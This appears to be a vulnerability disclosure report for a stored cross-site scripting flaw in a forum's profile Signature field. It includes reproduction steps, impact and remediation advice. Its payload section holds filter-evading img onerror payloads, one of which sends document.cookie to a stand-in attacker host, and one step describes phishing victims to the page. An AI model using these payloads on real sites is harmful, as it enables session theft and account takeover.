## Title
Authenticated Stored XSS in Forum `Signature` Field Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the forum at `https://forum.pwnedbox.site/`. Most input fields are masked in the source code, but the `Signature` field in `My Profile` renders its value as raw HTML in the preview pane without context-aware output encoding. An authenticated user can store a mixed-case `<ImG>` tag with an `onerror` handler, which executes arbitrary JavaScript whenever the signature is rendered.


## Vulnerable Endpoint
`https://forum.pwnedbox.site/`

## Payload Used
```
  cybrnoob'"<><ImG srC=X onerror=alert(1)>
  cybrnoob'"<><ImG srC=X onerror=\u0061lert(1)>
  cybrnoob'"<><ImG srC=X onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>
```
## POC / Steps to Reproduce
1. Create an account at the `https://forum.pwnedbox.site/`.
    <img width="960" height="540" alt="SCR-20261130-cbnf" src="https://github.com/user-attachments/assets/4563bc52-39e8-481c-bdae-b8fb2dd4944b" />

2. Proceed to the `Ask a Question` section and inspect which field reflects the input in source code.
   - Here it can be seen that all input is masked as this is a CMS application.
     <img width="960" height="540" alt="SCR-20261130-cctj" src="https://github.com/user-attachments/assets/4c01c6c1-b75c-453c-87dd-f0ca7b14548d" />
     <img width="960" height="540" alt="SCR-20261130-cdzz" src="https://github.com/user-attachments/assets/b565e044-3d35-4170-81a6-27017d9ccf86" />

3. Try the same in the `My Profile` section and inspect which field reflects the input in source code.
   - Here it can be seen that all input is masked as this is a CMS application.
    <img width="960" height="540" alt="SCR-20261130-cduy" src="https://github.com/user-attachments/assets/5e5e7ef4-afa0-472c-bfde-31c2b825e29f" />

4. Input a payload in the `Signature` field in the `My Profile` section and see if it reflected in the preview pane.
    <img width="960" height="540" alt="SCR-20261130-cdvz" src="https://github.com/user-attachments/assets/f04372c0-33d5-44b2-8c79-d1eb0dc6b889" />

5. Save the signature and view any post or profile page where the signature is rendered. The stored payload executes in the forum origin for every viewer.

6. Deliver the profile or thread URL to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
